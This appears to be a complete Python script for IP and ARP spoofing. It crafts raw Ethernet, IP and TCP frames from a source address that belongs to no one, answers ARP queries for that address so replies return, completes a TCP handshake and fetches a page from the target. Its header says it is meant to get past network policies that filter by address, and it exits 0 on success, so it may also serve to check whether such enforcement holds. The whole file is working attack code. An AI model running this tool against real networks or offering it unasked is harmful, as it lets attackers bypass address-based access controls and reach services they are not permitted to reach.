# TCP over a raw socket, from an address that is nobody's: the network policies go
# by addresses. raw.py <address> <port> <from>. Ends with 0 when it was answered.
import random
import socket
import struct
import sys
import time

target, port, me = sys.argv[1], int(sys.argv[2]), sys.argv[3]
packed = socket.inet_aton
s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.bind(("eth0", 0))
s.settimeout(0.3)
mac = s.getsockname()[4]
here = random.randint(20000, 60000)


def checksum(data):
    data += b"\0" * (len(data) % 2)
    total = sum(struct.unpack(f"!{len(data) // 2}H", data))
    total = (total >> 16) + (total & 0xFFFF)
    return ~(total + (total >> 16)) & 0xFFFF


def arp(kind, to_mac, to, ether):
    s.send(ether + mac + b"\x08\x06" + struct.pack("!HHBBH", 1, 0x800, 6, 4, kind) + mac + packed(me) + to_mac + to)


def frames(seconds):
    """What arrives, while it answers for the address."""
    end = time.time() + seconds
    while time.time() < end:
        try:
            f = s.recv(4096)
        except TimeoutError:
            continue
        if f[12:14] == b"\x08\x06" and f[20:22] == b"\0\1" and f[38:42] == packed(me):
            arp(2, f[22:28], f[28:32], f[22:28])
        yield f


def send(gate, seq, ack, flags, data=b""):
    tcp = struct.pack("!HHIIBBHHH", here, port, seq, ack, 5 << 4, flags, 64000, 0, 0)
    pseudo = packed(me) + packed(target) + struct.pack("!BBH", 0, 6, len(tcp) + len(data))
    tcp = tcp[:16] + struct.pack("!H", checksum(pseudo + tcp + data)) + tcp[18:]
    ip = struct.pack("!BBHHHBBH4s4s", 0x45, 0, 40 + len(data), 1, 0x4000, 64, 6, 0, packed(me), packed(target))
    ip = ip[:10] + struct.pack("!H", checksum(ip)) + ip[12:]
    s.send(gate + mac + b"\x08\x00" + ip + tcp + data)


arp(1, b"\0" * 6, packed(target), b"\xff" * 6)
gate = next((f[22:28] for f in frames(3) if f[12:14] == b"\x08\x06" and f[20:22] == b"\0\2" and f[28:32] == packed(target)), None)
if not gate:
    sys.exit("nobody has the address")
send(gate, 1000, 0, 2)
open_ = False
for f in frames(6):
    if f[12:14] != b"\x08\x00" or f[26:30] != packed(target) or f[30:34] != packed(me):
        continue
    tcp = f[34 : 14 + struct.unpack("!H", f[16:18])[0]]
    seq = struct.unpack("!I", tcp[4:8])[0]
    data = tcp[(tcp[12] >> 4) * 4 :]
    if not open_ and tcp[13] & 0x12 == 0x12:
        open_ = True
        send(gate, 1001, seq + 1, 16)
        send(gate, 1001, seq + 1, 24, b"GET / HTTP/1.0\r\n\r\n")
    elif data:
        print(data)
        sys.exit(0)
sys.exit("no answer")
